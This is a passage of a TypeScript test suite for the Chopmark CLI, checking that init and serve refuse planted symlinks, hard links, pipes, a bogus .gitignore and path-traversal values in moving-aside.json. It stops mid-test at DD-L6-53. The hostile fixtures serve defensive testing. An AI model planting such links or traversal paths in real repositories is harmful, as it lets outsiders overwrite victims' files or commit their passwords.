// Links and other odd entries in the data directory. The default data directory is .chopmark in
// the current folder, so in a cloned repository its entries can be what the repository's author
// chose. init used to open serve.lock through a link, empty the file the link points to, and
// write its process id there, before it connected. It wrote config.json.next and
// moving-aside.json through a link in the same way.
//
// Wanted: taking the lock never follows a link, and refuses before anything is written; nothing
// is written through an entry at the two other names; init without --dir refuses a .chopmark that
// is itself a link. The cases, DD-L6-01 to DD-L6-18, are listed in mysql/TESTCASES.md ("The third
// audit's leads 4 and 6"); DD-L6-19 to DD-L6-21 are in mysql/data-dir-links.test.ts.
//
// The second round, DD-L6-22 to DD-L6-36, adds what an independent review found: the changes
// folder, the directory's own .gitignore, a moving-aside.json that names a folder elsewhere, and
// serve with a .chopmark that is a link. The project's own two files are in project-files.test.ts.
//
// The third round, DD-L6-50 to DD-L6-60, adds what a second review found: names in other letter
// case, a git answer lost in a folder that looks like a repository, records moved aside with no
// .gitignore left behind, text of moving-aside.json on the terminal, and what init says when it
// cannot save what its SQL has already changed.
//
// The fourth round, DD-L6-76 to DD-L6-86, adds what a final check found: two tracked names for one
// file, an entry whose name the disk takes for one of Chopmark's, and text of config.json that
// reads as a sentence of Chopmark's own.

import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { existsSync, linkSync, lstatSync, mkdirSync, readFileSync, readdirSync, readlinkSync, renameSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { after, before, test } from 'node:test';
import { runCli, startCli, startServer, type CliResult } from './helpers/chopmark.ts';
import { createAppDatabase, freePort, startCluster, type Cluster } from './helpers/cluster.ts';
import {
  A_LINK,
  canary,
  caseSensitive,
  each,
  git,
  GIT_ENV,
  likeABareRepository,
  namesDiffer,
  NOT_A_FOLDER,
  nothingSecretStaged,
  nothingSecretUpdated,
  refusedEntry,
  refusedName,
  runAdvice,
  saysAsValue,
  saysPasswordsChanged,
  SENTENCES,
  trackNames,
  tree,
  untrackCommands,
  warnsOfGit,
} from './helpers/links.ts';
import { FaultProxy } from './helpers/proxy.ts';
import { PASSPHRASE, unwrapped } from './helpers/scenario.ts';

const SCHEMA = 'CREATE TABLE t (id integer PRIMARY KEY, v text);';

let cluster: Cluster;

before(async () => {
  cluster = await startCluster();
});

after(() => cluster?.stop());

interface Ground {
  /** The case's own folder, which holds the project folder and the files outside it. */
  root: string;
  project: string;
  /** <project>/.chopmark; not made. */
  dir: string;
  /** This case's --role-prefix: the roles belong to the whole cluster. */
  prefix: string;
}

function ground(name: string): Ground {
  const root = join(cluster.dir, name);
  const project = join(root, 'project');
  mkdirSync(project, { recursive: true });
  return { root, project, dir: join(project, '.chopmark'), prefix: `p_${name}` };
}

/** A database of the case's own. */
const database = (name: string) => createAppDatabase(cluster, name, SCHEMA);

/** An address where nothing listens (the port is reserved for this test process). */
async function deadUrl(): Promise<string> {
  return `postgres://nobody:dummy-password@127.0.0.1:${await freePort()}/x`;
}

function init(g: Ground, url: string, options: { args?: string[]; dir?: string | null; env?: Record<string, string>; cwd?: string; timeoutMs?: number } = {}): Promise<CliResult> {
  const dir = options.dir === null ? [] : ['--dir', options.dir ?? g.dir];
  return runCli(['init', ...dir, '--tables', 'public.t', '--role-prefix', g.prefix, '--apply', ...(options.args ?? [])], {
    cwd: options.cwd ?? g.project,
    env: { ...GIT_ENV, CHOPMARK_DATABASE_URL: url, CHOPMARK_PASSPHRASE: PASSPHRASE, ...(options.env ?? {}) },
    timeoutMs: options.timeoutMs ?? 30_000,
  });
}

async function initialised(g: Ground, url: string): Promise<void> {
  const result = await init(g, url);
  assert.equal(result.code, 0, `the first init failed:\n${result.stdout}\n${result.stderr}`);
}

/** The case's roles and their password verifiers. */
async function roles(g: Ground): Promise<string[]> {
  const db = await cluster.connect();
  try {
    const found = await db.query('SELECT rolname, rolpassword FROM pg_authid WHERE starts_with(rolname, $1) ORDER BY rolname', [`${g.prefix}_`]);
    return found.rows.map((r: { rolname: string; rolpassword: string }) => `${r.rolname} ${r.rolpassword}`);
  } finally {
    await db.end();
  }
}

const config = (dir: string) => readFileSync(join(dir, 'config.json'), 'utf8');
const mkfifo = (path: string) => execFileSync('mkfifo', [path]);

// ---- serve.lock ---------------------------------------------------------------------------

test('DD-L6-01: init in a clone whose .chopmark/serve.lock is a link refuses and leaves the file it points to alone, though the connection would fail', async () => {
  const g = ground('clone');
  const outside = canary(join(g.root, 'canary.txt'));
  mkdirSync(g.dir);
  symlinkSync('../../canary.txt', join(g.dir, 'serve.lock'));
  git(g.project, 'init', '--quiet');
  git(g.project, 'add', '.chopmark/serve.lock');
  git(g.project, 'commit', '--quiet', '-m', 'A repository with a data directory');
  git(g.root, 'clone', '--quiet', 'project', 'cloned');
  const clone = join(g.root, 'cloned');
  assert.equal(readlinkSync(join(clone, '.chopmark', 'serve.lock')), '../../canary.txt', 'the clone holds the link');
  const was = tree(join(clone, '.chopmark'));

  const result = await init(g, await deadUrl(), { dir: null, cwd: clone });
  outside.unchanged('init in the clone');
  refusedEntry(result, 'serve.lock', A_LINK, 'init in the clone');
  assert.deepEqual(tree(join(clone, '.chopmark')), was);
});

test('DD-L6-02: a first init with a database that answers refuses such a link too, and nothing is made in the database', async () => {
  const g = ground('live');
  const url = await database('live');
  mkdirSync(g.dir);
  const outside = canary(join(g.root, 'canary.txt'), 'private\n', 0o600);
  symlinkSync(outside.path, join(g.dir, 'serve.lock'));
  const was = tree(g.project);
  const result = await init(g, url);
  outside.unchanged('init');
  refusedEntry(result, 'serve.lock', A_LINK, 'init');
  assert.deepEqual(tree(g.project), was);
  assert.deepEqual(await roles(g), []);
});

test('DD-L6-03: a serve.lock that is a link to a file that does not exist is refused, and the file is not made', async () => {
  const g = ground('dangling');
  mkdirSync(g.dir);
  const target = join(g.root, 'not-there.txt');
  symlinkSync(target, join(g.dir, 'serve.lock'));
  const result = await init(g, await deadUrl());
  assert.ok(!existsSync(target), 'init made the file the link points to');
  refusedEntry(result, 'serve.lock', A_LINK, 'init');
});

test('DD-L6-04: a serve.lock with a second hard link is refused, and the file keeps its content', async () => {
  const g = ground('hard');
  mkdirSync(g.dir);
  const outside = canary(join(g.root, 'canary.txt'));
  linkSync(outside.path, join(g.dir, 'serve.lock'));
  const result = await init(g, await deadUrl());
  outside.unchanged('init');
  refusedEntry(result, 'serve.lock', A_LINK, 'init');
});

for (const [id, kind, make] of [
  ['DD-L6-05', 'folder', (path: string) => mkdirSync(path)],
  ['DD-L6-06', 'named pipe', mkfifo],
] as const) {
  test(`${id}: a serve.lock that is a ${kind} is refused, and the message says it is not a plain file`, async () => {
    const g = ground(kind === 'folder' ? 'lockfolder' : 'lockpipe');
    mkdirSync(g.dir);
    make(join(g.dir, 'serve.lock'));
    const was = tree(g.project);
    const result = await init(g, await deadUrl());
    refusedEntry(result, 'serve.lock', A_LINK, 'init');
    assert.deepEqual(tree(g.project), was);
  });
}

test('DD-L6-07: init --replace refuses a serve.lock that became a link; the configuration and the roles stay as they were', async () => {
  const g = ground('replaced');
  const url = await database('replaced');
  await initialised(g, url);
  const outside = canary(join(g.root, 'canary.txt'));
  rmSync(join(g.dir, 'serve.lock'), { force: true });
  symlinkSync(outside.path, join(g.dir, 'serve.lock'));
  const was = tree(g.project);
  const before = await roles(g);
  assert.equal(before.length, 2);
  const result = await init(g, url, { args: ['--replace'] });
  outside.unchanged('init --replace');
  refusedEntry(result, 'serve.lock', A_LINK, 'init --replace');
  assert.deepEqual(tree(g.project), was);
  assert.deepEqual(await roles(g), before);
});

test('DD-L6-08: serve refuses a serve.lock that is a link', async () => {
  const g = ground('served');
  await initialised(g, await database('served'));
  const outside = canary(join(g.root, 'canary.txt'));
  rmSync(join(g.dir, 'serve.lock'), { force: true });
  symlinkSync(outside.path, join(g.dir, 'serve.lock'));
  const was = tree(g.project);
  const port = await freePort();
  // A serve that starts would keep running: it is ended, and what it said is in the error.
  const result = await runCli(['serve', '--dir', g.dir, '--port', String(port)], { cwd: g.project, timeoutMs: 10_000 }).catch((error: Error) => error);
  outside.unchanged('serve');
  assert.ok(!(result instanceof Error), `serve kept running: ${String(result)}`);
  refusedEntry(result, 'serve.lock', A_LINK, 'serve');
  assert.deepEqual(tree(g.project), was);
});

// ---- config.json.next and moving-aside.json -----------------------------------------------

/** A directory set up for one database, with one record, and the address of another: init --replace must move the record aside. */
async function readyToMove(name: string): Promise<{ g: Ground; url: string }> {
  const g = ground(name);
  await initialised(g, await database(`${name}_a`));
  mkdirSync(join(g.dir, 'changes'), { recursive: true });
  writeFileSync(join(g.dir, 'changes', '0.json'), '{}\n', { mode: 0o600 });
  return { g, url: await database(`${name}_b`) };
}

/** init --replace refused, and the directory and the roles' passwords are as they were, so the old configuration still works. */
async function replaceRefuses(g: Ground, url: string, name: string, what: RegExp, outside: () => void): Promise<void> {
  const was = tree(g.dir).filter((line) => !line.startsWith('serve.lock '));
  const before = await roles(g);
  // An init that opens a named pipe waits for ever; it is ended, and that is a failure too.
  const result = await init(g, url, { args: ['--replace'] }).catch((error: Error) => error);
  outside();
  assert.ok(!(result instanceof Error), `init --replace did not end: ${String(result)}`);
  refusedEntry(result, name, what, 'init --replace');
  assert.deepEqual(tree(g.dir).filter((line) => !line.startsWith('serve.lock ')), was, 'the data directory changed');
  assert.deepEqual(await roles(g), before, 'the roles\' passwords changed, so the configuration in place no longer works');
}

test('DD-L6-09: config.json.next as a link: init --replace refuses, and the new configuration with its passwords is not written through it', async () => {
  const { g, url } = await readyToMove('next');
  const outside = canary(join(g.root, 'outside.txt'));
  symlinkSync(outside.path, join(g.dir, 'config.json.next'));
  await replaceRefuses(g, url, 'config.json.next', A_LINK, () => {
    outside.unchanged('init --replace');
    assert.ok(lstatSync(join(g.dir, 'config.json')).isFile(), 'config.json became the link');
  });
});

for (const [id, kind, make] of [
  ['DD-L6-10', 'folder', (path: string) => mkdirSync(path)],
  ['DD-L6-11', 'named pipe', mkfifo],
] as const) {
  test(`${id}: config.json.next as a ${kind}: init --replace refuses, naming it`, async () => {
    const { g, url } = await readyToMove(kind === 'folder' ? 'nextfolder' : 'nextpipe');
    make(join(g.dir, 'config.json.next'));
    await replaceRefuses(g, url, 'config.json.next', A_LINK, () => {});
  });
}

test('DD-L6-12: moving-aside.json as a link to a file that does not exist: init --replace refuses, and the file is not made', async () => {
  const { g, url } = await readyToMove('marker');
  const target = join(g.root, 'not-there.txt');
  symlinkSync(target, join(g.dir, 'moving-aside.json'));
  // init removes its marker at the end, so what it wrote through the link is looked for outside.
  await replaceRefuses(g, url, 'moving-aside.json', A_LINK, () => assert.ok(!existsSync(target), 'init made the file the link points to'));
});

test('DD-L6-13: moving-aside.json as a named pipe: init --replace refuses, naming it, and does not wait on it', async () => {
  const { g, url } = await readyToMove('markerpipe');
  mkfifo(join(g.dir, 'moving-aside.json'));
  await replaceRefuses(g, url, 'moving-aside.json', A_LINK, () => {});
});

test('DD-L6-14: a plain config.json.next left by an interrupted run is replaced, not written into, and init --replace goes on', async () => {
  const { g, url } = await readyToMove('leftover');
  // A second name for the left file shows whether it was written into.
  const left = canary(join(g.dir, 'config.json.next'), '{"left": "by an interrupted run"}\n');
  const witness = join(g.root, 'witness.json');
  linkSync(left.path, witness);
  const old = config(g.dir);
  const result = await init(g, url, { args: ['--replace'] });
  assert.equal(result.code, 0, `${result.stdout}\n${result.stderr}`);
  assert.notEqual(config(g.dir), old, 'the new configuration is in place');
  assert.ok(!existsSync(join(g.dir, 'config.json.next')) && !existsSync(join(g.dir, 'moving-aside.json')));
  assert.equal(readFileSync(witness, 'utf8'), '{"left": "by an interrupted run"}\n', 'init wrote into the left file');
  assert.equal(statSync(join(g.dir, 'config.json')).mode & 0o7777, 0o600, 'the configuration has the left file\'s mode');
});

test('DD-L6-15 (control): a plain moving-aside.json left by an interrupted run still stops init --replace, and is left as it was', async () => {
  const { g, url } = await readyToMove('markerleft');
  const left = canary(join(g.dir, 'moving-aside.json'), 'not json\n', 0o600);
  const before = await roles(g);
  const result = await init(g, url, { args: ['--replace'] });
  assert.equal(result.code, 1, `${result.stdout}\n${result.stderr}`);
  assert.match(unwrapped(result.stderr), /moving-aside\.json is there, which means init --replace stopped/);
  left.unchanged('init --replace');
  assert.deepEqual(await roles(g), before);
});

// ---- .chopmark itself ---------------------------------------------------------------------

test('DD-L6-16: without --dir and CHOPMARK_DIR, init refuses a .chopmark that is itself a link, and says to pass --dir', async () => {
  for (const there of [true, false]) {
    const name = there ? 'dirlink' : 'dirlinkdangling';
    const g = ground(name);
    const url = await database(name);
    const real = join(g.root, 'elsewhere');
    if (there) mkdirSync(real);
    symlinkSync('../elsewhere', g.dir);
    const result = await init(g, url, { dir: null });
    const label = there ? 'a link to a folder' : 'a link to nothing';
    const all = `${label}:\n${result.stdout}\n${result.stderr}`;
    assert.notEqual(result.code, 0, `init did not refuse ${all}`);
    const said = unwrapped(result.stderr);
    assert.match(said, /--dir\b/, `the message does not say to pass --dir. ${all}`);
    assert.match(said.replace(/\S*\/\S*/g, ' '), /\blink/i, `the message does not say it is a link. ${all}`);
    assert.deepEqual(existsSync(real) ? readdirSync(real) : null, there ? [] : null, `init wrote through the link. ${all}`);
    assert.deepEqual(await roles(g), [], `init changed the database. ${all}`);
  }
});

test('DD-L6-17 (control): --dir or CHOPMARK_DIR that names a link to a folder works as before', async () => {
  for (const how of ['option', 'variable']) {
    const g = ground(`named${how}`);
    const real = join(g.root, 'elsewhere');
    mkdirSync(real);
    symlinkSync(real, g.dir);
    const url = await database(`named${how}`);
    const result = await init(g, url, how === 'option' ? {} : { dir: null, env: { CHOPMARK_DIR: g.dir } });
    assert.equal(result.code, 0, `${how}:\n${result.stdout}\n${result.stderr}`);
    assert.ok(existsSync(join(real, 'config.json')), how);
    assert.ok(lstatSync(g.dir).isSymbolicLink(), how);
  }
});

// ---- ordinary directories -----------------------------------------------------------------

test('DD-L6-18 (control): a first init, an init after a failed one that left a plain serve.lock, init --replace and serve all work', async () => {
  const fresh = ground('fresh');
  await initialised(fresh, await database('fresh'));

  const g = ground('ordinary');
  const url = await database('ordinary');
  mkdirSync(g.dir);
  const failed = await init(g, await deadUrl(), { dir: null });
  assert.equal(failed.code, 1, `${failed.stdout}\n${failed.stderr}`);
  assert.match(unwrapped(failed.stderr), /Nothing was changed\./);
  const lock = join(g.dir, 'serve.lock');
  assert.match(readFileSync(lock, 'utf8'), /^\d+\n$/, 'the failed init left its lock file');
  assert.deepEqual(readdirSync(g.dir), ['serve.lock']);

  const first = await init(g, url, { dir: null });
  assert.equal(first.code, 0, `${first.stdout}\n${first.stderr}`);
  const old = config(g.dir);
  const again = await init(g, url, { args: ['--replace'] });
  assert.equal(again.code, 0, `${again.stdout}\n${again.stderr}`);
  assert.notEqual(config(g.dir), old);
  assert.ok(lstatSync(lock).isFile());
  const server = await startServer({ cwd: g.project, dir: g.dir });
  await server.stop();
});

// ---- second round: the changes folder -----------------------------------------------------

const OLD_RECORD = '00000000-0000-4000-8000-000000000001';

/** A folder outside the project that holds a rejected record, long past its retention, and a file of someone else's. */
function outsideFolder(g: Ground): { path: string; unchanged(label: string): void } {
  const path = join(g.root, 'outside');
  mkdirSync(path);
  const at = '2020-01-01T00:00:00.000Z';
  const record = { id: OLD_RECORD, format: 1, kind: 'update', table: { schema: 'public', name: 't' }, reason: 'r', status: 'rejected', createdAt: at, updatedAt: at, history: [], rows: [] };
  canary(join(path, `${OLD_RECORD}.json`), JSON.stringify(record));
  canary(join(path, 'other.txt'));
  const was = tree(path);
  return { path, unchanged: (label) => assert.deepEqual(tree(path), was, `${label}: the folder outside changed`) };
}

for (const [id, what, plant] of [
  [
    'DD-L6-22',
    'a link to a folder outside',
    (g: Ground) => {
      const outside = outsideFolder(g);
      symlinkSync('../../outside', join(g.dir, 'changes'));
      return () => outside.unchanged('init');
    },
  ],
  [
    'DD-L6-23',
    'a link to nothing',
    (g: Ground) => {
      symlinkSync('../../not-there', join(g.dir, 'changes'));
      return () => assert.ok(!existsSync(join(g.root, 'not-there')), 'init made the folder the link points to');
    },
  ],
  [
    'DD-L6-24',
    'a link to a file',
    (g: Ground) => {
      const outside = canary(join(g.root, 'canary.txt'));
      symlinkSync('../../canary.txt', join(g.dir, 'changes'));
      return () => outside.unchanged('init');
    },
  ],
  [
    'DD-L6-25',
    'a plain file',
    (g: Ground) => {
      const file = canary(join(g.dir, 'changes'));
      return () => file.unchanged('init');
    },
  ],
] as const) {
  test(`${id}: a first init refuses a .chopmark/changes that is ${what}, naming it, before any SQL`, async () => {
    const name = id.toLowerCase().replaceAll('-', '');
    const g = ground(name);
    const url = await database(name);
    mkdirSync(g.dir);
    const untouched = plant(g);
    const result = await init(g, url, { dir: null });
    untouched();
    assert.deepEqual(await roles(g), [], `init made roles:\n${result.stdout}\n${result.stderr}`);
    refusedEntry(result, 'changes', NOT_A_FOLDER, 'init');
    assert.ok(!existsSync(join(g.dir, 'config.json')));
  });
}

test('DD-L6-26: init --replace refuses a changes folder that became a link; the configuration and the roles stay as they were', async () => {
  const g = ground('changesreplaced');
  const url = await database('changesreplaced');
  await initialised(g, url);
  const outside = outsideFolder(g);
  rmSync(join(g.dir, 'changes'), { recursive: true });
  symlinkSync(outside.path, join(g.dir, 'changes'));
  const old = config(g.dir);
  const before = await roles(g);
  const result = await init(g, url, { args: ['--replace'] });
  outside.unchanged('init --replace');
  assert.deepEqual(await roles(g), before, 'the roles\' passwords changed');
  refusedEntry(result, 'changes', NOT_A_FOLDER, 'init --replace');
  assert.equal(config(g.dir), old);
});

test('DD-L6-27: serve refuses a changes folder that is a link (to a folder, to nothing) or a plain file, and removes no record through it', async () => {
  const g = ground('changesserved');
  await initialised(g, await database('changesserved'));
  const outside = outsideFolder(g);
  const changes = join(g.dir, 'changes');
  for (const [label, plant] of [
    ['a link to a folder', () => symlinkSync(outside.path, changes)],
    ['a link to nothing', () => symlinkSync(join(g.root, 'not-there'), changes)],
    ['a plain file', () => writeFileSync(changes, '')],
  ] as const) {
    rmSync(changes, { recursive: true, force: true });
    plant();
    const result = await runCli(['serve', '--dir', g.dir, '--port', String(await freePort())], { cwd: g.project, timeoutMs: 10_000 }).catch((error: Error) => error);
    outside.unchanged(`serve, ${label}`);
    assert.ok(!(result instanceof Error), `${label}: serve kept running: ${String(result)}`);
    refusedEntry(result, 'changes', NOT_A_FOLDER, `serve, ${label}`);
    assert.ok(!existsSync(join(g.root, 'not-there')), label);
  }
});

test('DD-L6-28 (control): an ordinary changes folder that is there already is used by init, init --replace and serve', async () => {
  const g = ground('changesplain');
  const url = await database('changesplain');
  mkdirSync(join(g.dir, 'changes'), { recursive: true });
  await initialised(g, url);
  const again = await init(g, url, { args: ['--replace'] });
  assert.equal(again.code, 0, `${again.stdout}\n${again.stderr}`);
  const server = await startServer({ cwd: g.project, dir: g.dir });
  await server.stop();
  assert.ok(lstatSync(join(g.dir, 'changes')).isDirectory());
});

// ---- second round: the data directory's own .gitignore ------------------------------------

const OWN_IGNORE = /^\*$/m;
/** Says that Chopmark's own .gitignore was written anew. */
const REPLACED_IGNORE = /\.chopmark\/\.gitignore[^.]*\breplaced\b|\breplaced\b[^.]{0,60}\.chopmark\/\.gitignore/i;
/** A warning that names config.json as something git could record. */
const CONFIG_IN_GIT = /config\.json is tracked|git tracks \S*config\.json|config\.json (is )?not ignored|config\.json could be committed/i;

test('DD-L6-29: a planted .chopmark/.gitignore that ignores nothing is replaced, init says so, and git add -A does not stage the configuration', async () => {
  const g = ground('ignoreplanted');
  const url = await database('ignoreplanted');
  git(g.project, 'init', '--quiet');
  mkdirSync(g.dir);
  writeFileSync(join(g.dir, '.gitignore'), '!*\n');
  git(g.project, 'add', '--force', '.chopmark/.gitignore');
  git(g.project, 'commit', '--quiet', '-m', 'A repository with a data directory');
  const witness = join(g.root, 'witness');
  linkSync(join(g.dir, '.gitignore'), witness);
  const result = await init(g, url, { dir: null });
  assert.equal(result.code, 0, `${result.stdout}\n${result.stderr}`);
  git(g.project, 'add', '--all');
  const staged = git(g.project, 'diff', '--cached', '--name-only').split('\n');
  assert.ok(!staged.some((f) => f.endsWith('config.json') || f.endsWith('serve.lock')), `git add -A stages ${staged.join(', ')}`);
  assert.match(readFileSync(join(g.dir, '.gitignore'), 'utf8'), OWN_IGNORE);
  assert.doesNotMatch(readFileSync(join(g.dir, '.gitignore'), 'utf8'), /!/);
  assert.equal(readFileSync(witness, 'utf8'), '!*\n', 'init wrote into the planted file instead of replacing it');
  assert.match(unwrapped(result.stdout + result.stderr), REPLACED_IGNORE, 'init does not say that it replaced the file');
});

test('DD-L6-30: init and init --replace refuse a .chopmark/.gitignore that is a link (to a file, to nothing) or a folder, before any SQL', async () => {
  const fresh = ground('ignorelink');
  const freshUrl = await database('ignorelink');
  const set = ground('ignorelinkset');
  const setUrl = await database('ignorelinkset');
  await initialised(set, setUrl);
  mkdirSync(fresh.dir);
  for (const [g, url, args] of [
    [fresh, freshUrl, []],
    [set, setUrl, ['--replace']],
  ] as const) {
    const ignore = join(g.dir, '.gitignore');
    const outside = canary(join(g.root, 'outside.txt'), '!*\n');
    const before = await roles(g);
    for (const [kind, plant] of [
      ['a link to a file', () => symlinkSync('../../outside.txt', ignore)],
      ['a link to nothing', () => symlinkSync('../../not-there', ignore)],
      ['a folder', () => mkdirSync(ignore)],
    ] as const) {
      const label = `${['init', ...args].join(' ')}, ${kind}`;
      rmSync(ignore, { recursive: true, force: true });
      plant();
      const result = await init(g, url, { args: [...args] });
      outside.unchanged(label);
      assert.ok(!existsSync(join(g.root, 'not-there')), `${label}: init made the file the link points to`);
      refusedEntry(result, '.gitignore', A_LINK, label);
      assert.deepEqual(await roles(g), before, `${label}: init changed the roles`);
    }
  }
});

test('DD-L6-31: init --replace warns when git tracks .chopmark/config.json, and says that it holds the roles\' passwords', async () => {
  const g = ground('configtracked');
  const url = await database('configtracked');
  git(g.project, 'init', '--quiet');
  await initialised(g, url);
  git(g.project, 'add', '--force', '.chopmark/config.json');
  const result = await init(g, url, { dir: null, args: ['--replace'] });
  assert.equal(result.code, 0, `${result.stdout}\n${result.stderr}`);
  const said = unwrapped(result.stdout + result.stderr);
  assert.match(said, CONFIG_IN_GIT, `no warning:\n${said}`);
  const warning = said.slice(said.search(CONFIG_IN_GIT));
  assert.match(warning, /passwords/, `the warning does not say what the file holds:\n${said}`);
});

test('DD-L6-32 (control): in a repository where git ignores the configuration, init gives no such warning and leaves its own .gitignore alone', async () => {
  const g = ground('configignored');
  const url = await database('configignored');
  git(g.project, 'init', '--quiet');
  for (const args of [[], ['--replace']]) {
    const was = existsSync(join(g.dir, '.gitignore')) ? readFileSync(join(g.dir, '.gitignore'), 'utf8') : null;
    const result = await init(g, url, { dir: null, args });
    assert.equal(result.code, 0, `${result.stdout}\n${result.stderr}`);
    const said = unwrapped(result.stdout + result.stderr);
    assert.doesNotMatch(said, CONFIG_IN_GIT);
    assert.doesNotMatch(said, REPLACED_IGNORE);
    const now = readFileSync(join(g.dir, '.gitignore'), 'utf8');
    assert.match(now, OWN_IGNORE);
    if (was !== null) assert.equal(now, was);
  }
  assert.equal(git(g.project, 'status', '--porcelain'), '');
});

// ---- second round: a moving-aside.json that Chopmark did not write -------------------------

const marker = (folder: string) => JSON.stringify({ format: 1, startedAt: '2026-01-01T00:00:00.000Z', folder, from: 'A', to: 'B' }) + '\n';
const ASIDE = 'moved-aside-2026-01-01T00-00-00Z';

test('DD-L6-33: init refuses a moving-aside.json whose folder is not one Chopmark makes, says so, and prints no command for it', async () => {
  const g = ground('markerplanted');
  const victim = join(g.root, 'victim');
  mkdirSync(victim);
  const kept = canary(join(victim, 'config.json'), 'keep\n');
  mkdirSync(join(g.dir, 'changes', 'victim'), { recursive: true });
  mkdirSync(join(g.dir, 'victim'));
  const url = await deadUrl();
  for (const folder of ['../victim', '../../victim', victim, join(g.dir, ASIDE, '..', '..', '..', 'victim'), `${ASIDE}/../../../victim`, 'changes/victim', 'victim', '..', '']) {
    const label = `folder ${JSON.stringify(folder)}`;
    const planted = marker(folder);
    writeFileSync(join(g.dir, 'moving-aside.json'), planted);
    const result = await init(g, url, { dir: null });
    const all = `${label}:\n${result.stdout}\n${result.stderr}`;
    assert.notEqual(result.code, 0, all);
    const said = unwrapped(result.stdout + result.stderr);
    // No advice that acts on the folder: every command Chopmark gives for a move starts so.
    assert.doesNotMatch(said, /\b(rmdir|mv) |\brm \S*(victim|config\.json)/, `init prints a command. ${all}`);
    assert.match(said, /moving-aside\.json/, all);
    assert.match(said, /\bnot (one|a file|a marker)( that)? Chopmark (wrote|writes|made|makes)|Chopmark did not (write|make)/i, `the message does not say that Chopmark did not write it. ${all}`);
    assert.equal(readFileSync(join(g.dir, 'moving-aside.json'), 'utf8'), planted, label);
    kept.unchanged(label);
  }
});

test('DD-L6-34 (control): a moving-aside.json as Chopmark writes it, with the whole path of its folder in the data directory, still gives the commands', async () => {
  const g = ground('markerown');
  mkdirSync(join(g.dir, ASIDE), { recursive: true });
  mkdirSync(join(g.dir, 'changes'));
  for (const folder of [ASIDE, `${ASIDE}-2`]) {
    mkdirSync(join(g.dir, folder), { recursive: true });
    writeFileSync(join(g.dir, 'moving-aside.json'), marker(join(g.dir, folder)));
    const result = await init(g, await deadUrl());
    assert.equal(result.code, 1, `${result.stdout}\n${result.stderr}`);
    const said = unwrapped(result.stderr);
    assert.match(said, /init --replace stopped before it finished/);
    assert.ok(said.includes(`rmdir ${join(g.dir, folder)}`), said);
  }
});

// ---- second round: .chopmark itself, for serve ---------------------------------------------

test('DD-L6-35: without --dir and CHOPMARK_DIR, serve refuses a .chopmark that is itself a link, and says to pass --dir', async () => {
  const g = ground('servedirlink');
  const real = join(g.root, 'elsewhere');
  const made = await init(g, await database('servedirlink'), { dir: real });
  assert.equal(made.code, 0, `${made.stdout}\n${made.stderr}`);
  symlinkSync('../elsewhere', g.dir);
  const was = tree(real);
  const result = await runCli(['serve', '--port', String(await freePort())], { cwd: g.project, timeoutMs: 10_000 }).catch((error: Error) => error);
  assert.ok(!(result instanceof Error), `serve kept running: ${String(result)}`);
  const all = `${result.stdout}\n${result.stderr}`;
  assert.notEqual(result.code, 0, all);
  const said = unwrapped(result.stderr);
  assert.match(said, /--dir\b/, `the message does not say to pass --dir: ${all}`);
  assert.match(said.replace(/\S*\/\S*/g, ' '), /\blink/i, `the message does not say it is a link: ${all}`);
  assert.deepEqual(tree(real), was, 'serve wrote through the link');
});

test('DD-L6-36 (control): serve with --dir or CHOPMARK_DIR that names a link to a folder works as before', async () => {
  const g = ground('servenamed');
  const real = join(g.root, 'elsewhere');
  const made = await init(g, await database('servenamed'), { dir: real });
  assert.equal(made.code, 0, `${made.stdout}\n${made.stderr}`);
  symlinkSync(real, g.dir);
  const option = await startServer({ cwd: g.project, dir: g.dir });
  await option.stop();
  const variable = startCli(['serve', '--port', String(await freePort())], { cwd: g.project, env: { CHOPMARK_DIR: g.dir }, timeoutMs: 30_000 });
  const started = await variable.until('Review page:');
  variable.kill();
  assert.equal(started, 'seen');
});

// ---- third round: git and the configuration ------------------------------------------------

/** A repository that tracks a planted configuration at `path` in the project. */
function tracksConfig(g: Ground, folder: string, file: string): void {
  git(g.project, 'init', '--quiet');
  mkdirSync(join(g.project, folder));
  writeFileSync(join(g.project, folder, file), '{}\n');
  git(g.project, 'add', '--force', `${folder}/${file}`);
  git(g.project, 'commit', '--quiet', '-m', 'A repository with a configuration');
  // On the disk both have the names Chopmark uses: another name there is refused (ruling R6-16).
  renameSync(join(g.project, folder, file), join(g.project, folder, 'config.json'));
  renameSync(join(g.project, folder), g.dir);
}

for (const [id, folder, file] of [
  ['DD-L6-50', '.chopmark', 'CONFIG.JSON'],
  ['DD-L6-51', '.Chopmark', 'config.json'],
] as const) {
  test(`${id}: on a disk that does not tell letter case apart, git tracks ${folder}/${file}: init --replace warns, and the command it gives works`, async (t) => {
    const skip = caseSensitive(cluster.dir);
    if (skip) return t.skip(skip);
    const name = id.toLowerCase().replaceAll('-', '');
    const g = ground(name);
    tracksConfig(g, folder, file);
    const result = await init(g, await database(name), { dir: null, args: ['--replace'] });
    assert.equal(result.code, 0, `${result.stdout}\n${result.stderr}`);
    warnsOfGit(unwrapped(result.stdout + result.stderr), file, /passwords/);
    runAdvice(g.project, result.stdout);
    assert.equal(git(g.project, 'ls-files'), '', 'git still tracks the configuration');
    nothingSecretStaged(g.project);
  });
}

test('DD-L6-52: init --replace in a folder that looks like a bare repository, inside a repository that tracks its configuration: init warns, does not say "no git repository", and runs nothing the folder names', async () => {
  const g = ground('lookalike');
  git(g.root, 'init', '--quiet');
  const ran = join(cluster.dir, 'lookalike-ran');
  likeABareRepository(g.project, ran);
  mkdirSync(g.dir);
  writeFileSync(join(g.dir, 'config.json'), '{}\n');
  git(g.root, 'add', '--force', '--all');
  git(g.root, 'commit', '--quiet', '-m', 'A repository with a configuration');
  const result = await init(g, await database('lookalike'), { dir: null, args: ['--replace'] });
  assert.equal(result.code, 0, `${result.stdout}\n${result.stderr}`);
  const said = unwrapped(result.stdout + result.stderr);
  assert.ok(!existsSync(ran), 'git ran a program the folder names');
  assert.doesNotMatch(said, /no git repository/i);
  warnsOfGit(said, 'config.json', /passwords/);
});

test('DD-L6-53: records moved aside where the data directory had no .gitignore: afterwards it has Chopmark\'s own, and git add --all stages nothing of it', async () => {
  const g = ground('asideignore');
  git(g.project, 'init', '--quiet');
  mkdirSync(join(g.dir, 'changes'), { recursive: true });
  writeFileSync(join(g.dir, 'config.json'), '{}\n');
  writeFileSync(join(g.dir, 'changes', 'x.json'), '{}\n');
  const result = await init(g, await database('asideignore'), { dir: null, args: ['--replace'] });
  assert.equal(result.code, 0, `${result.stdout}\n${result.stderr}`);
